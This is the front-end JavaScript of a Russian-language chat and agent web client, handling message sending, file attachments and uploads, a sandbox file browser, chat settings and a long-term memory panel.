const TEXT_EXT = /\.(txt|md|csv|tsv|json|jsonl|xml|html?|css|js|mjs|ts|tsx|jsx|py|rb|go|rs|java|kt|c|h|cpp|hpp|cs|php|sh|bash|zsh|ps1|ya?ml|toml|ini|cfg|conf|env|sql|log|tex|srt|vtt)$/i;

async function send(textOverride) {
  if (state.running) return;
  const text = (textOverride ?? $('#input').value).trim();
  if (!text && !state.attachments.length) return;
  $('#btn-send').disabled = true;
  try {
    const conv = await ensureConversation();
    let finalText = text;
    const images = [];
    const uploaded = [];
    for (const a of state.attachments) {
      if (a.kind === 'image') { images.push(a.dataUrl); continue; }
      if (conv.mode === 'agent') {
        const path = `/workspace/uploads/${a.name}`;
        await api(`/conversations/${conv.id}/upload?path=${encodeURIComponent(path)}`, { method: 'PUT', raw: a.file });
        uploaded.push(`${path} (${fmtSize(a.size)})`);
      } else {
        if (!TEXT_EXT.test(a.name) || a.size > 400 * 1024) throw new Error(`В режиме «Чат» можно прикреплять только текстовые файлы до 400 КБ (${a.name}). Переключитесь в режим «Агент».`);
        const content = await a.file.text();
        finalText += `\n\n📎 Файл ${a.name}:\n\`\`\`${extOf(a.name)}\n${content}\n\`\`\``;
      }
    }
    if (uploaded.length) finalText += `\n\n📎 Загруженные файлы:\n${uploaded.map((u) => `- ${u}`).join('\n')}`;
    await api(`/conversations/${conv.id}/messages`, { method: 'POST', body: { content: finalText, images } });
    $('#input').value = '';
    autosize();
    state.attachments = [];
    renderAttachments();
    state.msgs.push({ role: 'user', content: images.length ? [{ type: 'text', text: finalText }, ...images.map((url) => ({ type: 'image_url', image_url: { url } }))] : finalText, meta: {} });
    beginRun();
    loadConversations().catch(() => {});
  } catch (e) {
    toast(e.message, 'error');
  } finally {
    $('#btn-send').disabled = false;
  }
}

function beginRun() {
  state.running = true;
  startLive();
  state.autoScroll = true;
  updateComposer();
  renderThread();
  const b = $('#messages'); b.scrollTop = b.scrollHeight;
  openStream(0);
}

async function regenerate() {
  if (!state.current || state.running) return;
  try {
    await api(`/conversations/${state.current.id}/regenerate`, { method: 'POST', body: {} });
    let lastUser = -1;
    state.msgs.forEach((m, i) => { if (m.role === 'user') lastUser = i; });
    state.msgs = state.msgs.slice(0, lastUser + 1);
    beginRun();
  } catch (e) { toast(e.message, 'error'); }
}

async function continueRun() {
  if (!state.current || state.running) return;
  try {
    await api(`/conversations/${state.current.id}/continue`, { method: 'POST', body: {} });
    state.msgs.push({ role: 'user', content: 'Продолжай.', meta: {} });
    beginRun();
  } catch (e) { toast(e.message, 'error'); }
}

function editMessage(m, body) {
  const ta = h('textarea', {}, textOf(m.content));
  const images = imagesOf(m.content);
  const box = h('div', { class: 'edit-box' }, ta, h('div', { class: 'row' },
    h('button', { class: 'btn small', onclick: () => renderThread() }, 'Отмена'),
    h('button', { class: 'btn small primary', onclick: async () => {
      try {
        await api(`/conversations/${state.current.id}/edit`, { method: 'POST', body: { messageId: m.id, content: ta.value, images } });
        const idx = state.msgs.findIndex((x) => x.id === m.id);
        state.msgs = state.msgs.slice(0, idx);
        state.msgs.push({ role: 'user', content: images.length ? [{ type: 'text', text: ta.value }, ...images.map((url) => ({ type: 'image_url', image_url: { url } }))] : ta.value, meta: {} });
        beginRun();
      } catch (e) { toast(e.message, 'error'); }
    } }, 'Сохранить и отправить')));
  body.replaceChildren(box);
  ta.focus();
}

// ====================== Вложения ======================
function renderAttachments() {
  $('#attachments').replaceChildren(...state.attachments.map((a, i) => h('div', { class: 'chip' },
    a.kind === 'image' ? h('img', { src: a.dataUrl, alt: '' }) : h('span', { text: '📄' }),
    h('span', { text: `${a.name} · ${fmtSize(a.size)}` }),
    h('button', { title: 'Убрать', onclick: () => { state.attachments.splice(i, 1); renderAttachments(); } }, '✕'))));
}

function imageToDataUrl(file) {
  return new Promise((resolve, reject) => {
    const url = URL.createObjectURL(file);
    const img = new Image();
    img.onload = () => {
      URL.revokeObjectURL(url);
      const max = 1600;
      const scale = Math.min(1, max / Math.max(img.width, img.height));
      if (scale === 1 && file.size < 1.5 * 1024 * 1024 && /^image\/(png|jpeg|webp|gif)$/.test(file.type)) {
        const r = new FileReader();
        r.onload = () => resolve(r.result);
        r.onerror = reject;
        r.readAsDataURL(file);
        return;
      }
      const c = document.createElement('canvas');
      c.width = Math.round(img.width * scale);
      c.height = Math.round(img.height * scale);
      c.getContext('2d').drawImage(img, 0, 0, c.width, c.height);
      resolve(c.toDataURL('image/jpeg', 0.88));
    };
    img.onerror = () => { URL.revokeObjectURL(url); reject(new Error('Не удалось прочитать изображение')); };
    img.src = url;
  });
}

async function addFiles(files) {
  for (const f of files) {
    if (state.attachments.length >= 10) { toast('Не больше 10 вложений', 'error'); break; }
    const name = f.name.replace(/[/\\]/g, '_').replace(/^\.+/, '_') || 'file';
    if (f.type.startsWith('image/') && !/svg/.test(f.type)) {
      try { state.attachments.push({ kind: 'image', name, size: f.size, dataUrl: await imageToDataUrl(f) }); } catch (e) { toast(e.message, 'error'); }
    } else {
      if (f.size > 100 * 1024 * 1024) { toast(`${name}: больше 100 МБ`, 'error'); continue; }
      state.attachments.push({ kind: 'file', name, size: f.size, file: f });
    }
  }
  renderAttachments();
}

$('#btn-attach').onclick = () => $('#file-input').click();
$('#file-input').onchange = (e) => { addFiles([...e.target.files]); e.target.value = ''; };
$('#input').addEventListener('paste', (e) => {
  const files = [...(e.clipboardData?.files || [])];
  if (files.length) { e.preventDefault(); addFiles(files); }
});
let dragDepth = 0;
window.addEventListener('dragenter', (e) => { if (e.dataTransfer?.types?.includes('Files')) { dragDepth++; $('#drop-overlay').classList.remove('hidden'); } });
window.addEventListener('dragleave', () => { dragDepth = Math.max(0, dragDepth - 1); if (!dragDepth) $('#drop-overlay').classList.add('hidden'); });
window.addEventListener('dragover', (e) => e.preventDefault());
window.addEventListener('drop', (e) => {
  e.preventDefault();
  dragDepth = 0;
  $('#drop-overlay').classList.add('hidden');
  if (e.dataTransfer?.files?.length) addFiles([...e.dataTransfer.files]);
});

// ====================== Файлы песочницы ======================
$('#btn-files').onclick = () => {
  state.filesOpen = !state.filesOpen;
  localStorage.setItem('filesOpen', state.filesOpen ? '1' : '0');
  renderHeader();
  if (state.filesOpen) {
    if (state.current) loadFiles(state.filesDir).catch((e) => toast(e.message, 'error'));
    else toast('Файлы появятся после первого сообщения');
  }
};
$('#files-close').onclick = () => { state.filesOpen = false; localStorage.setItem('filesOpen', '0'); renderHeader(); };
$('#files-refresh').onclick = () => loadFiles(state.filesDir).catch((e) => toast(e.message, 'error'));
$('#files-upload').onclick = () => $('#files-upload-input').click();
$('#files-upload-input').onchange = async (e) => {
  const conv = await ensureConversation();
  for (const f of e.target.files) {
    try {
      await api(`/conversations/${conv.id}/upload?path=${encodeURIComponent(`${state.filesDir}/${f.name.replace(/[/\\]/g, '_')}`)}`, { method: 'PUT', raw: f });
    } catch (err) { toast(`${f.name}: ${err.message}`, 'error'); }
  }
  e.target.value = '';
  toast('Загружено');
  loadFiles(state.filesDir).catch(() => {});
};
$('#files-mkdir').onclick = async () => {
  if (!state.current) return;
  const name = await promptModal('Новая папка', '', 'имя папки');
  if (!name) return;
  try {
    await api(`/conversations/${state.current.id}/mkdir`, { method: 'POST', body: { path: `${state.filesDir}/${name}` } });
    loadFiles(state.filesDir);
  } catch (e) { toast(e.message, 'error'); }
};
$('#files-archive').onclick = () => {
  if (!state.current) return;
  downloadUrl(`/api/conversations/${state.current.id}/archive?path=${encodeURIComponent(state.filesDir)}`);
};

function downloadUrl(url) {
  const a = h('a', { href: url, download: '' });
  document.body.append(a);
  a.click();
  a.remove();
}

async function loadFiles(dir) {
  if (!state.current) return;
  const list = $('#files-list');
  list.replaceChildren(h('div', { class: 'files-empty' }, h('span', { class: 'spinner' }), ' Загрузка…'));
  let d;
  try {
    d = await api(`/conversations/${state.current.id}/files?path=${encodeURIComponent(dir)}`);
  } catch (e) {
    list.replaceChildren(h('div', { class: 'files-empty', text: e.message }));
    throw e;
  }
  state.filesDir = d.dir;
  // хлебные крошки
  const crumbs = $('#files-crumbs');
  crumbs.replaceChildren();
  const parts = d.dir.split('/').filter(Boolean);
  let acc = '';
  parts.forEach((p, i) => {
    acc += `/${p}`;
    const target = acc;
    if (i) crumbs.append(h('span', { text: '/' }));
    crumbs.append(h('button', { onclick: () => loadFiles(target) }, p));
  });
  list.replaceChildren();
  if (d.dir !== '/workspace') {
    list.append(h('div', { class: 'file-row', onclick: () => loadFiles(d.dir.split('/').slice(0, -1).join('/') || '/workspace') }, h('span', { text: '⬆️' }), h('span', { class: 'fname', text: '..' })));
  }
  if (!d.items.length) list.append(h('div', { class: 'files-empty', text: 'Папка пуста. Агент будет сохранять сюда результаты.' }));
  for (const f of d.items) {
    const icon = f.type === 'dir' ? '📁' : f.type === 'link' ? '🔗' : /\.(png|jpe?g|gif|webp|bmp)$/i.test(f.name) ? '🖼' : '📄';
    const row = h('div', { class: 'file-row', title: f.path, onclick: () => (f.type === 'dir' ? loadFiles(f.path) : previewFile(f)) },
      h('span', { text: icon }), h('span', { class: 'fname', text: f.name }),
      f.type === 'file' ? h('span', { class: 'fsize', text: fmtSize(f.size) }) : null,
      h('span', { class: 'frow-actions' },
        f.type === 'file' ? h('button', { class: 'icon-btn', title: 'Скачать', onclick: (e) => { e.stopPropagation(); downloadUrl(`/api/conversations/${state.current.id}/download?path=${encodeURIComponent(f.path)}`); } }, '⤓') : null,
        f.type === 'dir' ? h('button', { class: 'icon-btn', title: 'Скачать архивом', onclick: (e) => { e.stopPropagation(); downloadUrl(`/api/conversations/${state.current.id}/archive?path=${encodeURIComponent(f.path)}`); } }, '⤓') : null,
        h('button', { class: 'icon-btn', title: 'Удалить', onclick: async (e) => {
          e.stopPropagation();
          if (!await confirmModal('Удалить?', f.path, 'Удалить', 'Отмена', true)) return;
          try { await api(`/conversations/${state.current.id}/file?path=${encodeURIComponent(f.path)}`, { method: 'DELETE' }); loadFiles(state.filesDir); } catch (err) { toast(err.message, 'error'); }
        } }, '🗑')));
    list.append(row);
  }
}

async function previewFile(f) {
  const convId = state.current.id;
  const dl = () => downloadUrl(`/api/conversations/${convId}/download?path=${encodeURIComponent(f.path)}`);
  openModal(f.name, h('div', { class: 'files-empty' }, h('span', { class: 'spinner' }), ' Загрузка…'), [], { wide: true });
  try {
    const d = await api(`/conversations/${convId}/file?path=${encodeURIComponent(f.path)}`);
    let body;
    if (d.kind === 'image') body = h('img', { class: 'preview-img', src: d.dataUrl, alt: f.name });
    else if (d.kind === 'binary') body = h('p', { class: 'muted', text: `Двоичный файл, ${fmtSize(d.size)}. Скачайте его, чтобы открыть.` });
    else if (d.ext === 'md') body = renderMarkdown(d.text);
    else body = highlightPre(d.text, LANG_BY_EXT[d.ext]);
    const nodes = [body];
    if (d.truncated) nodes.unshift(h('p', { class: 'muted', text: 'Показана только часть файла.' }));
    openModal(f.path, nodes, [
      d.kind === 'text' ? h('button', { class: 'btn', onclick: () => copyText(d.text) }, 'Копировать') : null,
      h('button', { class: 'btn primary', onclick: dl }, 'Скачать'),
    ].filter(Boolean), { wide: true });
  } catch (e) {
    openModal(f.name, h('p', { class: 'error-text', text: e.message }), [h('button', { class: 'btn primary', onclick: dl }, 'Скачать')]);
  }
}

// ====================== Настройки ======================
function settingsForm(s, { withModeModel = false, mode, model } = {}) {
  const f = {};
  const field = (label, input, hint) => h('div', { class: 'field' }, h('label', { text: label }), input, hint ? h('div', { class: 'hint', text: hint }) : null);
  const nodes = [];
  if (withModeModel) {
    f.mode = h('select', {}, h('option', { value: 'agent', text: '🛠 Агент (с песочницей)' }), h('option', { value: 'chat', text: '💬 Чат' }));
    f.mode.value = mode;
    f.model = h('select', {}, state.models.map((m) => h('option', { value: m.id, text: m.id })));
    if (model && ![...f.model.options].some((o) => o.value === model)) f.model.append(h('option', { value: model, text: model }));
    f.model.value = model;
    nodes.push(field('Режим новых чатов', f.mode), field('Модель новых чатов', f.model));
  }
  f.system = h('textarea', { placeholder: 'Например: «Отвечай кратко», «Я разработчик на Go», «Пиши код с комментариями на русском»' }, s.system_prompt || '');
  nodes.push(field('Дополнительные инструкции (системный промпт)', f.system));

  f.tempDefault = h('input', { type: 'checkbox' });
  f.tempDefault.checked = s.temperature === null;
  f.temp = h('input', { type: 'range', min: 0, max: 2, step: 0.05, value: s.temperature ?? 0.7 });
  const tempVal = h('span', { text: s.temperature ?? 'по умолчанию' });
  const syncTemp = () => { f.temp.disabled = f.tempDefault.checked; tempVal.textContent = f.tempDefault.checked ? 'по умолчанию' : f.temp.value; };
  f.temp.oninput = syncTemp; f.tempDefault.onchange = syncTemp; syncTemp();
  nodes.push(field('Температура', h('div', { class: 'inline' }, h('label', { class: 'switch' }, f.tempDefault, 'авто'), f.temp, tempVal), 'Ниже — точнее и предсказуемее, выше — креативнее.'));

  f.effort = h('select', {}, [['default', 'По умолчанию модели'], ['none', 'Выключено (быстрее)'], ['low', 'Низкий'], ['medium', 'Средний'], ['high', 'Высокий'], ['max', 'Максимальный']]
    .map(([v, t]) => h('option', { value: v, text: t })));
  f.effort.value = s.reasoning_effort;
  nodes.push(field('Глубина размышлений', f.effort, 'Размышления оплачиваются как выходные токены.'));

  f.maxTokens = h('input', { type: 'number', min: 256, max: 128000, step: 256, value: s.max_tokens });
  nodes.push(field('Максимум токенов в ответе', f.maxTokens));

  f.network = h('input', { type: 'checkbox' });
  f.network.checked = !!s.network;
  nodes.push(field('Песочница', h('label', { class: 'switch' }, f.network, 'Доступ в интернет (pip, apt, curl)'), 'При изменении контейнер пересоздаётся; файлы в /workspace сохраняются.'));

  f.steps = h('input', { type: 'number', min: 1, max: 500, value: s.max_steps });
  nodes.push(field('Максимум шагов агента за один ответ', f.steps));

  const read = () => ({
    system_prompt: f.system.value,
    temperature: f.tempDefault.checked ? null : Number(f.temp.value),
    reasoning_effort: f.effort.value,
    max_tokens: Number(f.maxTokens.value),
    network: f.network.checked,
    max_steps: Number(f.steps.value),
  });
  return { nodes, read, f };
}

$('#btn-chat-settings').onclick = async () => {
  if (!state.current) { openDefaults(); return; }
  const c = state.current;
  const form = settingsForm(c.settings);
  openModal(`Настройки чата «${c.title}»`, form.nodes, [
    h('button', { class: 'btn', onclick: async () => {
      try {
        await api('/settings', { method: 'PUT', body: { mode: c.mode, model: c.model, settings: form.read() } });
        state.defaults = (await api('/settings')).defaults;
        toast('Сохранено как настройки по умолчанию');
      } catch (e) { toast(e.message, 'error'); }
    } }, 'Сделать по умолчанию'),
    h('button', { class: 'btn primary', onclick: async () => {
      await patchConv(c.id, { settings: form.read() });
      closeModal();
      toast('Настройки сохранены');
    } }, 'Сохранить'),
  ]);
};

async function openDefaults() {
  const d = state.defaults;
  const form = settingsForm(d.settings, { withModeModel: true, mode: d.mode, model: d.model });
  openModal('Настройки по умолчанию для новых чатов', form.nodes, [
    h('button', { class: 'btn', onclick: () => closeModal() }, 'Отмена'),
    h('button', { class: 'btn primary', onclick: async () => {
      try {
        const r = await api('/settings', { method: 'PUT', body: { mode: form.f.mode.value, model: form.f.model.value, settings: form.read() } });
        state.defaults = r.defaults;
        closeModal();
        renderHeader();
        toast('Сохранено');
      } catch (e) { toast(e.message, 'error'); }
    } }, 'Сохранить'),
  ]);
}
$('#btn-defaults').onclick = openDefaults;

$('#btn-export').onclick = () => {
  if (!state.current) { toast('Сначала начните чат'); return; }
  downloadUrl(`/api/conversations/${state.current.id}/export`);
};

// ====================== Память ======================
async function openMemory() {
  let list;
  try { list = (await api('/memory')).memories; } catch (e) { toast(e.message, 'error'); return; }
  const input = h('input', { type: 'text', placeholder: 'Новый факт, например «Меня зовут Павел, пишу на Python»', maxlength: 500 });
  const rows = list.map((m) => h('div', { class: 'mem-row' },
    h('div', { class: 'mem-text', text: m.text }),
    h('button', { class: 'icon-btn', title: 'Изменить', onclick: async () => {
      const t = await promptModal('Изменить запись', m.text);
      if (t && t.trim()) { await api(`/memory/${m.id}`, { method: 'PATCH', body: { text: t } }).catch((e) => toast(e.message, 'error')); }
      openMemory();
    } }, '✎'),
    h('button', { class: 'icon-btn', title: 'Удалить', onclick: async () => { await api(`/memory/${m.id}`, { method: 'DELETE' }).catch(() => {}); openMemory(); } }, '🗑')));
  const add = async () => {
    if (!input.value.trim()) return;
    try { await api('/memory', { method: 'POST', body: { text: input.value } }); openMemory(); } catch (e) { toast(e.message, 'error'); }
  };
  input.addEventListener('keydown', (e) => { if (e.key === 'Enter') add(); });
  openModal('🧠 Долговременная память', [
    h('p', { class: 'muted', text: 'Эти факты видит модель во всех чатах. Агент сам добавляет сюда важное, а вы можете редактировать записи. Не храните здесь пароли.' }),
    rows.length ? h('div', {}, rows) : h('div', { class: 'files-empty', text: 'Память пуста' }),
    h('div', { class: 'mem-add' }, input, h('button', { class: 'btn primary', onclick: add }, 'Добавить')),
  ]);
}
$('#btn-memory').onclick = openMemory;

// ====================== Боковая панель (мобильные) ======================
function closeSidebar() { $('#sidebar').classList.remove('open'); $('#sidebar-backdrop').classList.remove('show'); }
$('#btn-open-sidebar').onclick = () => { $('#sidebar').classList.add('open'); $('#sidebar-backdrop').classList.add('show'); };
$('#btn-close-sidebar').onclick = closeSidebar;
$('#sidebar-backdrop').onclick = closeSidebar;
$('#btn-new').onclick = () => { newChatScreen(); closeSidebar(); };

document.addEventListener('keydown', (e) => {
  if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'k') { e.preventDefault(); $('#search').focus(); }
  if (e.key === 'Escape' && !$('#modal').classList.contains('hidden')) closeModal(null);
});

window.addEventListener('popstate', () => {
  const m = location.pathname.match(/^\/c\/([\w-]{16})$/);
  if (m) openConversation(m[1]); else newChatScreen();
});

// ====================== Запуск ======================
async function boot(reconnect = false) {
  let me;
  try { me = await api('/me'); } catch { return; }
  state.me = me;
  if (!me.authenticated) { showLogin(); return; }
  $('#app').classList.remove('hidden');
  try { state.defaults = (await api('/settings')).defaults; } catch { state.defaults = { mode: 'agent', model: '', settings: {} }; }
  await Promise.all([loadModels(), loadConversations()]);
  const m = location.pathname.match(/^\/c\/([\w-]{16})$/);
  if (m) await openConversation(m[1], { keepScroll: reconnect });
  else newChatScreen();
}

boot();
